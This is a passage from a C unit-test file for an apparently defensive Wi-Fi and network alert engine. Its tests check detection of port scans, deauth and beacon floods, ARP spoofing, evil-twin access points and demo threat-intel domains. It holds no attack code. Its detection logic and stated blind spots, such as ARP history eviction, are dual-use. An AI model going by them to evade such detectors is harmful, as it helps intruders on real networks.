#include <pthread.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <time.h>
#include "ssid_watch.h"
#include "attack_hw.h"
#include "runner.h"
#include "tui.h"
#include "jsonl.h"
#include "fragattack.h"
#include "eapol_log.h"
#include "db.h"
#include "assoc_track.h"
#include "action_snoop.h"
#include "karma_detect.h"
#include "wifi_assess.h"
#include "sloth.h"
#include "alerts.h"
#include "http_log.h"
#include "sensor_health.h"
#include "views/alerts.h"
#include "beacon_snoop.h"
#include "auth_track.h"
#include "mle.h"
#include "ownership.h"
#include "inventory.h"
#include "wired_attach.h"
#include "transit.h"
#include "rf_quality.h"
#include "flood_window.h"
#include "sloth_clock.h"
#include "wps_track.h"
#include "pm_forge.h"
#include "queue_evict.h"
#include "eap_parse.h"
#include "eap_track.h"
#include "ctrl_frames.h"
#include "tune.h"
#include "name_res_feed.h"
#include "dns_log.h"
#include "http_log.h"
#include "threat_intel.h"
#include "tmp_dir.h"

/* Helpers — build state with the exact preconditions a rule needs. */

static void seed_state(sloth_state_t *s) {
    memset(s, 0, sizeof(*s));
}

static void add_scan(sloth_state_t *s, const char *ip, int ports, int flagged) {
    scan_entry_t *e = &s->scan_entries[s->scan_count++];
    snprintf(e->ip, sizeof(e->ip), "%s", ip);
    e->port_count = ports;
    e->flagged    = flagged;
    e->first_seen = time(NULL);
    e->last_seen  = time(NULL);
}

/* A flood as the rule sees it (#88): a (BSSID, victim) impact aggregate
 * whose window threshold was met just now, plus the observation row
 * that fed it. */
static void add_deauth_flood_full(sloth_state_t *s,
                                   const uint8_t dst_mac[6],
                                   const uint8_t bssid[6],
                                   uint16_t reason, int count) {
    time_t now = time(NULL);
    deauth_event_t *e = &s->deauth_events[s->deauth_count++];
    memset(e, 0, sizeof(*e));
    memcpy(e->dst,   dst_mac, 6);
    memcpy(e->src,   bssid,   6);
    memcpy(e->bssid, bssid,   6);
    e->reason       = reason;
    e->reason_valid = 1;
    e->subtype      = 12;
    e->count        = count;
    e->flood        = 1;
    e->first_seen   = now;
    e->last_seen    = now;
    e->flood_last   = now;

    deauth_victim_t *v = &s->deauth_victims[s->deauth_victim_count++];
    memset(v, 0, sizeof(*v));
    memcpy(v->victim, dst_mac, 6);
    memcpy(v->bssid,  bssid,   6);
    v->reason       = reason;
    v->reason_valid = 1;
    v->frames       = count;
    v->peak_win     = count < FLOOD_WIN_CAP ? count : FLOOD_WIN_CAP;
    v->streams      = 1;
    v->flood        = 1;
    v->first_seen   = now;
    v->last_seen    = now;
    v->flood_last   = now;
}

static void add_deauth_flood(sloth_state_t *s, const uint8_t dst_mac[6]) {
    static const uint8_t bssid[6] = {0x00,0x00,0x5e,0x00,0x53,0x01};
    add_deauth_flood_full(s, dst_mac, bssid, 7, 20);
}

static void add_dns_nxdomain(sloth_state_t *s, const char *src,
                              const char *qname, time_t ts) {
    if (s->dns_log_count >= MAX_DNS_LOG) return;
    dns_log_entry_t *e = &s->dns_log[s->dns_log_count++];
    snprintf(e->src,    sizeof(e->src),    "%s", src);
    snprintf(e->qname,  sizeof(e->qname),  "%s", qname);
    snprintf(e->qtype,  sizeof(e->qtype),  "A");
    snprintf(e->answer, sizeof(e->answer), "NXDOMAIN");
    e->is_resp = 1;
    e->ts      = ts;
}

static void add_dns_query(sloth_state_t *s, const char *src, const char *qname) {
    if (s->dns_log_count >= MAX_DNS_LOG) return;
    dns_log_entry_t *e = &s->dns_log[s->dns_log_count++];
    snprintf(e->src,    sizeof(e->src),    "%s", src);
    snprintf(e->qname,  sizeof(e->qname),  "%s", qname);
    snprintf(e->qtype,  sizeof(e->qtype),  "A");
    e->ts = time(NULL);
}

static void add_conn(sloth_state_t *s, const char *remote, uint16_t port) {
    conn_t *c = &s->conns[s->conn_count++];
    snprintf(c->local_addr,  sizeof(c->local_addr),  "192.168.1.5");
    snprintf(c->remote_addr, sizeof(c->remote_addr), "%s", remote);
    c->local_port  = 12345;
    c->remote_port = port;
    c->proto       = PROTO_TCP;
}

static int find_alert(const sloth_state_t *s, alert_type_t type) {
    for (int i = 0; i < s->alert_count; i++)
        if (s->alerts[i].type == type) return i;
    return -1;
}

/* ':' count of a key — how many components the builder emitted. */
static int key_colons(const char *k) {
    int n = 0;
    for (; *k; k++) if (*k == ':') n++;
    return n;
}

/* ── Rule firing ─────────────────────────────────────────── */

static void test_port_scan_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);

    alerts_update(&s);
    ASSERT_GT(s.alert_count, 0);
    int idx = find_alert(&s, ALERT_TYPE_PORT_SCAN);
    ASSERT(idx >= 0);
    /* PORT_SCAN is LOW — reconnaissance, not an active attack. */
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
    ASSERT_STR(s.alerts[idx].title, "PORT_SCAN");
}

static void test_port_scan_not_flagged_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 3, 0);   /* below threshold, not flagged */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PORT_SCAN), -1);
}

/* A burst of distinct new BSSIDs (mdk-style flood) trips the rule; a
 * handful of stable APs does not. Exercises beacon_record → the
 * new-BSSID rate counter → rule_beacon_flood end-to-end. */
static void test_beacon_flood_fires(void) {
    alerts_clear();
    beacon_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < BEACON_FLOOD_THRESH + 5; i++) {
        uint8_t b[6] = { 0x02, 0x00, 0x00, 0x00,
                         (uint8_t)(i >> 8), (uint8_t)(i & 0xff) };
        beacon_record(b, "FreeWiFi", -40, 6, "OPEN", 100, NULL);
    }
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_BEACON_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_beacon_flood_few_no_fire(void) {
    alerts_clear();
    beacon_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 5; i++) {
        uint8_t b[6] = { 0x02, 0x00, 0x00, 0x00, 0x00, (uint8_t)i };
        beacon_record(b, "Home", -50, 6, "WPA2", 100, NULL);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_BEACON_FLOOD), -1);
}

static void test_auth_flood_fires(void) {
    alerts_clear();
    auth_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01 };
    time_t now = time(NULL);
    for (int i = 0; i < AUTH_FLOOD_THRESH + 5; i++) auth_observe(ap, now);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_AUTH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "aa:bb:cc:dd:ee:01") != NULL);
}

static void test_auth_flood_quiet_no_fire(void) {
    alerts_clear();
    auth_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ap[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x02 };
    time_t now = time(NULL);
    for (int i = 0; i < 5; i++) auth_observe(ap, now);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_AUTH_FLOOD), -1);
}

static void test_deauth_flood_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = { 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff };
    add_deauth_flood(&s, mac);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* Kills the mac_to_str byte-index mutations (line 25) AND the
 * rule_deauth_flood detail-format mutations (lines 119-121): both
 * formatted MACs must appear in canonical lowercase-hex byte order,
 * and the reason/count must surface verbatim. */
static void test_deauth_flood_detail_content(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x12,0x34,0x56,0x78,0x9a,0xbc};
    uint8_t bssid[6] = {0xde,0xad,0xbe,0xef,0x00,0x42};
    add_deauth_flood_full(&s, dst, bssid, /*reason*/ 7, /*count*/ 25);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    const char *d = s.alerts[idx].detail;
    ASSERT(strstr(d, "12:34:56:78:9a:bc") != NULL);
    ASSERT(strstr(d, "de:ad:be:ef:00:42") != NULL);
    ASSERT(strstr(d, "reason=7")  != NULL);
    ASSERT(strstr(d, "observed 25 frames") != NULL);
    ASSERT(strstr(d, "peak 25 in 5s") != NULL);
    /* Observed frames, not established disruption (#88). */
    ASSERT(strstr(d, "sender unverified") != NULL);
    ASSERT(strstr(d, "disruption not confirmed") != NULL);
    /* Dedup key is "deauth:<victim>@<bssid>" (#88): one alert per
     * station per BSS, so two APs' broadcast deauths stay apart. */
    ASSERT(strstr(s.alerts[idx].key,
                  "deauth:12:34:56:78:9a:bc@de:ad:be:ef:00:42") != NULL);
}

/* -- Evidence-ring citations on the alert - issue #92 ---------
 *
 * A wireless detection has no IP to export packets on, so the alert
 * engine's only route back to the frames is the evidence-ring event
 * IDs the detector carries. These pin the hand-off: the engine copies
 * the detector's IDs onto the alert, in order, and a rule that cites
 * nothing leaves the field empty rather than inheriting a neighbour's.
 */

static void test_deauth_flood_alert_carries_the_cited_ids(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x12,0x34,0x56,0x78,0x9a,0xbc};
    uint8_t bssid[6] = {0xde,0xad,0xbe,0xef,0x00,0x42};
    add_deauth_flood_full(&s, dst, bssid, 7, 25);
    deauth_victim_t *v = &s.deauth_victims[s.deauth_victim_count - 1];
    v->evidence_ids[0] = 4001;
    v->evidence_ids[1] = 4002;
    v->evidence_ids[2] = 4003;
    v->evidence_id_count = 3;

    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const alert_t *a = &s.alerts[idx];
        ASSERT_EQ(a->evidence_id_count, 3);
        ASSERT_EQ((long long)a->evidence_ids[0], 4001LL);
        ASSERT_EQ((long long)a->evidence_ids[1], 4002LL);
        ASSERT_EQ((long long)a->evidence_ids[2], 4003LL);
        ASSERT_EQ((long long)a->evidence_ids[3], 0LL);
        /* There is no flow to export on - the IDs are the whole of the
           evidence path for this rule. */
        ASSERT_EQ(a->match_ip[0], '\0');
    }
}

static void test_a_rule_with_no_evidence_cites_nothing(void) {
    /* Every other rule still passes NULL, 0. The field must read empty
       rather than whatever the engine slot last held. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PORT_SCAN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ(s.alerts[idx].evidence_id_count, 0);
        ASSERT_EQ((long long)s.alerts[idx].evidence_ids[0], 0LL);
    }
}

/* Re-firing the same incident must re-read the detector's IDs, not keep
   the ones the incident opened with: the ring evicts as the burst runs,
   so the opening IDs stop resolving while the newest still do. */
static void test_a_refired_incident_cites_the_current_ids(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x12,0x34,0x56,0x78,0x9a,0xbc};
    uint8_t bssid[6] = {0xde,0xad,0xbe,0xef,0x00,0x42};
    add_deauth_flood_full(&s, dst, bssid, 7, 25);
    deauth_victim_t *v = &s.deauth_victims[s.deauth_victim_count - 1];
    v->evidence_ids[0] = 5001;
    v->evidence_id_count = 1;
    alerts_update(&s);

    v->evidence_ids[0] = 5009;
    v->evidence_ids[1] = 5010;
    v->evidence_id_count = 2;
    alerts_update(&s);

    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const alert_t *a = &s.alerts[idx];
        ASSERT_EQ(a->evidence_id_count, 2);
        ASSERT_EQ((long long)a->evidence_ids[0], 5009LL);
        ASSERT_EQ((long long)a->evidence_ids[1], 5010LL);
    }
}

/* A detector handing over more IDs than the alert can hold must be
   clamped, not allowed to write past the array. ALERT_EVIDENCE_IDS and
   DEAUTH_EVIDENCE_IDS are the same today, so this is reachable only by
   lying about the count - which is exactly the input the clamp exists
   for. */
static void test_an_overlong_citation_count_is_clamped(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x12,0x34,0x56,0x78,0x9a,0xbd};
    uint8_t bssid[6] = {0xde,0xad,0xbe,0xef,0x00,0x43};
    add_deauth_flood_full(&s, dst, bssid, 7, 25);
    deauth_victim_t *v = &s.deauth_victims[s.deauth_victim_count - 1];
    for (int i = 0; i < DEAUTH_EVIDENCE_IDS; i++)
        v->evidence_ids[i] = (uint64_t)(6000 + i);
    v->evidence_id_count = DEAUTH_EVIDENCE_IDS + 4;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT_EQ(s.alerts[idx].evidence_id_count, ALERT_EVIDENCE_IDS);
}

static void test_nxdomain_burst_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    time_t now = time(NULL);
    for (int i = 0; i < ALERT_NXDOMAIN_THRESH; i++) {
        char qn[32];
        snprintf(qn, sizeof(qn), "miss%d.example", i);
        add_dns_nxdomain(&s, "10.0.0.50", qn, now);
    }
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_NXDOMAIN_BURST) >= 0);
}

static void test_nxdomain_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    time_t now = time(NULL);
    for (int i = 0; i < ALERT_NXDOMAIN_THRESH - 1; i++) {
        char qn[32];
        snprintf(qn, sizeof(qn), "miss%d.example", i);
        add_dns_nxdomain(&s, "10.0.0.50", qn, now);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NXDOMAIN_BURST), -1);
}

static void test_nxdomain_outside_window_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    time_t old = time(NULL) - (ALERT_NXDOMAIN_WINDOW_S + 10);
    for (int i = 0; i < ALERT_NXDOMAIN_THRESH + 5; i++) {
        char qn[32];
        snprintf(qn, sizeof(qn), "miss%d.example", i);
        add_dns_nxdomain(&s, "10.0.0.50", qn, old);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NXDOMAIN_BURST), -1);
}

static void test_threat_domain_fires_on_ioc(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dns_query(&s, "192.168.1.5", "malware.testing.com");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_THREAT_DOMAIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    /* The embedded list is synthetic. The operator reads this row, not
     * the docs, so the row is where it has to say "demo" (#96). */
    ASSERT(strstr(s.alerts[idx].detail, "demo IOC") != NULL);
}

static void test_threat_domain_clean_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dns_query(&s, "192.168.1.5", "google.com");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_THREAT_DOMAIN), -1);
}

static void test_threat_ip_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_conn(&s, "192.0.2.66", 443);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_THREAT_IP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "demo IOC") != NULL);
}

static void seed_arp(sloth_state_t *s, const char *ip,
                      uint8_t a, uint8_t b, uint8_t c,
                      uint8_t d, uint8_t e, uint8_t f) {
    if (s->arp_count >= MAX_ARP_ENTRIES) return;
    arp_entry_t *ar = &s->arp_entries[s->arp_count++];
    memset(ar, 0, sizeof(*ar));
    snprintf(ar->ip, sizeof(ar->ip), "%s", ip);
    ar->mac[0] = a; ar->mac[1] = b; ar->mac[2] = c;
    ar->mac[3] = d; ar->mac[4] = e; ar->mac[5] = f;
}

static void test_arp_spoof_no_alert_on_first_obs(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_arp(&s, "192.168.1.1", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ARP_SPOOF), -1);
}

static void test_arp_spoof_fires_on_mac_change(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_arp(&s, "192.168.1.1", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    alerts_update(&s);

    /* Second poll — same IP, different MAC. */
    s.arp_count = 0;
    seed_arp(&s, "192.168.1.1", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x99);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ARP_SPOOF);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_arp_spoof_silent_on_same_mac(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_arp(&s, "192.168.1.1", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    alerts_update(&s);
    s.arp_count = 0;
    seed_arp(&s, "192.168.1.1", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ARP_SPOOF), -1);
}

static void test_arp_spoof_skips_multicast_mac(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Multicast bit set (0x01) — ARP shouldn't normally see this,
     * but the rule should defensively skip. */
    seed_arp(&s, "224.0.0.1", 0x01, 0x00, 0x5e, 0x00, 0x00, 0x01);
    alerts_update(&s);
    s.arp_count = 0;
    seed_arp(&s, "224.0.0.1", 0x01, 0x00, 0x5e, 0x00, 0x00, 0xff);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ARP_SPOOF), -1);
}

/* Kills the `all_zero = 1` init mutation AND the `j < 6` byte-loop bound
 * mutations: if the rule ever stops skipping an all-zero MAC, it will
 * subsequently treat the all-zero MAC as a legitimate observation and
 * fire ARP_SPOOF the next time a real MAC appears for that IP. */
static void test_arp_spoof_skips_all_zero_mac(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_arp(&s, "10.0.0.42", 0, 0, 0, 0, 0, 0);
    alerts_update(&s);
    s.arp_count = 0;
    /* If the all-zero MAC was recorded, a real MAC for the same IP
     * will now look like a spoof. The rule must have skipped, so this
     * is treated as a first observation and no alert fires. */
    seed_arp(&s, "10.0.0.42", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ARP_SPOOF), -1);
}

/* Kills const-mutations on the snprintf byte indices (lines 209-215):
 * if mac[k] indices drift, the formatted MAC strings in the alert
 * detail will no longer match the canonical form. */
static void test_arp_spoof_detail_contains_both_macs(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Both MACs use even first-byte (multicast bit clear) so the rule
     * doesn't skip them — 0x11 would have looked random but its LSB
     * marks it as multicast. */
    seed_arp(&s, "192.168.1.7", 0x10, 0x22, 0x33, 0x44, 0x55, 0x66);
    alerts_update(&s);
    s.arp_count = 0;
    seed_arp(&s, "192.168.1.7", 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ARP_SPOOF);
    ASSERT(idx >= 0);
    /* New MAC must appear, formatted byte-by-byte in canonical order. */
    ASSERT(strstr(s.alerts[idx].detail, "aa:bb:cc:dd:ee:ff") != NULL);
    /* Old MAC must appear too — detail is "X now claims MAC Y (was Z)". */
    ASSERT(strstr(s.alerts[idx].detail, "10:22:33:44:55:66") != NULL);
    /* IP must appear as the subject of the alert. */
    ASSERT(strstr(s.alerts[idx].detail, "192.168.1.7") != NULL);
}

/* The history is a STAB_OLDEST table since #110. Before that it refused
 * every new IP forever once MAX_ARP_ENTRIES had been seen, and the test
 * that stood here encoded that refusal as its premise: it asserted that
 * the 257th IP was NOT recorded and so could flip its MAC unalerted.
 * The premise expired with the policy — the change IS the fix — so this
 * test pins the replacement contract instead, in three parts:
 *   1. the 257th IP evicts the least-recently-seen row and the loss is
 *      tallied as evict_arp_hist;
 *   2. the newcomer IS recorded, so a MAC flip on it fires ARP_SPOOF;
 *   3. the evicted IP, back with a different MAC, is a fresh baseline
 *      and does not fire — the documented cost of eviction.
 * Overflow safety is covered by the same fill: the bound is stab_t's
 * cap now, and ASan fails the suite on a write past it.
 *
 * The old test was also green for the wrong reason: its overflow IP
 * carried MAC 01:02:03:04:05:06, multicast bit set, which the rule
 * skips before it ever reaches the table — the guard it claimed to
 * kill was never exercised. The MACs below are unicast (0x02). */
static void test_arp_spoof_history_full_evicts_oldest_and_tallies(void) {
    alerts_clear();
    sh_evict_reset();
    sloth_state_t s; seed_state(&s);
    /* Saturate history with MAX_ARP_ENTRIES distinct IPs, each a fresh
     * observation. We can't fit them all in one poll (arp_entries is
     * also MAX_ARP_ENTRIES wide), so chunk in batches. */
    char ip[32];
    int total = 0;
    while (total < MAX_ARP_ENTRIES) {
        s.arp_count = 0;
        int batch = MAX_ARP_ENTRIES - total;
        if (batch > 64) batch = 64;
        for (int i = 0; i < batch; i++) {
            snprintf(ip, sizeof(ip), "10.%d.%d.1",
                     (total + i) / 256, (total + i) % 256);
            seed_arp(&s, ip, 0x02, 0xbb, 0xcc, 0xdd,
                     (uint8_t)((total + i) >> 8),
                     (uint8_t)(total + i));
        }
        alerts_update(&s);
        total += batch;
    }
    ASSERT_EQ((int)sh_evict_count(SH_EVICT_ARP_HIST), 0);   /* full is not loss */

    /* 1. A 257th IP evicts the oldest row — 10.0.0.1, first in and, with
     *    every stamp within the same second or two, first among the
     *    equal-oldest — and the eviction is tallied. No alert: it is a
     *    first observation. */
    s.arp_count = 0;
    seed_arp(&s, "172.16.0.99", 0x02, 0x02, 0x03, 0x04, 0x05, 0x06);
    alerts_update(&s);
    ASSERT_EQ((int)sh_evict_count(SH_EVICT_ARP_HIST), 1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ARP_SPOOF), -1);

    /* 2. It was recorded, so a different MAC on the next poll is a spoof.
     *    Under the old rule this IP was never recorded and this flip was
     *    silent — which is what the old test asserted. */
    s.arp_count = 0;
    seed_arp(&s, "172.16.0.99", 0x9a, 0x88, 0x77, 0x66, 0x55, 0x44);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ARP_SPOOF);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT(strstr(s.alerts[idx].detail, "172.16.0.99") != NULL);

    /* 3. The evicted IP returns with a new MAC: no row remembers its old
     *    one, so this is a baseline, not a second spoof — and its return
     *    evicts the next-oldest row, so the tally moves again. */
    s.arp_count = 0;
    seed_arp(&s, "10.0.0.1", 0x02, 0x0e, 0x0a, 0x0d, 0x0b, 0x0e);
    alerts_update(&s);
    int spoofs_for_returned_ip = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_ARP_SPOOF &&
            strstr(s.alerts[i].detail, "10.0.0.1 now") != NULL)
            spoofs_for_returned_ip++;
    ASSERT_EQ(spoofs_for_returned_ip, 0);
    ASSERT_EQ((int)sh_evict_count(SH_EVICT_ARP_HIST), 2);
}

/* ── Evil-twin AP ────────────────────────────────────────── */

static void add_beacon(sloth_state_t *s, const char *ssid,
                        const uint8_t bssid[6], const char *enc) {
    if (s->beacon_count >= MAX_BEACON_APS) return;
    beacon_ap_t *b = &s->beacon_aps[s->beacon_count++];
    memset(b, 0, sizeof(*b));
    snprintf(b->ssid, sizeof(b->ssid), "%s", ssid);
    memcpy(b->bssid, bssid, 6);
    snprintf(b->enc, sizeof(b->enc), "%s", enc);
    b->channel    = 6;
    b->signal_dbm = -55;
    b->last_seen  = time(NULL);
    /* Mirror what beacon_record does on insert — fp.oui = bssid[0..2]. */
    b->fp.oui[0] = bssid[0];
    b->fp.oui[1] = bssid[1];
    b->fp.oui[2] = bssid[2];
}

static void test_evil_twin_open_plus_wpa2_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x01};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x02};
    add_beacon(&s, "Cafe-Free", a, "OPEN");
    add_beacon(&s, "Cafe-Free", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_evil_twin_two_wpa2_no_fire(void) {
    /* Legit mesh / multi-AP enterprise — same SSID + same strong
     * security across BSSIDs. No alert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x01};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x02};
    add_beacon(&s, "Office", a, "WPA2");
    add_beacon(&s, "Office", b, "WPA2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

static void test_evil_twin_two_open_no_fire(void) {
    /* Both BSSIDs OPEN — common at airports, no strong sibling to
     * mismatch against. No alert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x01};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x02};
    add_beacon(&s, "Airport-Free", a, "OPEN");
    add_beacon(&s, "Airport-Free", b, "OPEN");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

static void test_evil_twin_different_ssids_no_fire(void) {
    /* OPEN AP and WPA2 AP with DIFFERENT SSIDs — coincidence, not
     * twin. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x01};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0x02};
    add_beacon(&s, "Open-Net", a, "OPEN");
    add_beacon(&s, "Locked",   b, "WPA2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

/* Kills the per-byte snprintf mutations on both BSSIDs (lines 594-599):
 * the detail string must contain the SSID and both BSSIDs in canonical
 * lowercase-hex byte order. */
static void test_evil_twin_detail_contains_bssids_and_ssid(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Distinctive byte patterns so a wrong index would render a
     * visibly-different string. */
    uint8_t a[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0xdd,0xee,0xff};
    add_beacon(&s, "TwinNet", a, "OPEN");
    add_beacon(&s, "TwinNet", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    const char *d = s.alerts[idx].detail;
    ASSERT(strstr(d, "TwinNet")           != NULL);
    ASSERT(strstr(d, "11:22:33:44:55:66") != NULL);
    ASSERT(strstr(d, "a8:bb:cc:dd:ee:ff") != NULL);
    /* Dedup key is the canonical pair key (#89) — rule id, ordered
     * BSSID pair, site, security profile. Stable across the (a,b) /
     * (b,a) iteration ordering. */
    ASSERT(strstr(s.alerts[idx].key, "twin:11:22:33:44:55:66:"
                                     "a8:bb:cc:dd:ee:ff::") != NULL);
}

/* Same SSID + same cipher + DIFFERENT vendor OUI — fires the new
 * fingerprint-based WARN branch (Pineapple / ESP32 mimicking a legit
 * AP's security). Dedup key is the canonical `twin-fp` pair key, which
 * coexists with the CRIT `twin` key for the same pair. */
static void test_evil_twin_same_cipher_diff_oui_fires_warn(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};  /* OUI = a8:bb:cc */
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};  /* OUI = 11:22:33 */
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].key, "twin-fp:11:22:33:44:55:66:"
                                     "a8:bb:cc:01:02:03::WPA2/WPA2") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "Cafe-Net") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "a8:bb:cc:01:02:03") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "11:22:33:44:55:66") != NULL);
}

/* ── Cross-vendor infrastructure is weighted, not trusted (#51/#89) ──
 *
 * Scene from docs/personas/wifi-surveyor.md S2.1: a router and a
 * store-bought range extender from a different vendor, both beaconing
 * the client's SSID with identical security. Same SSID, same cipher,
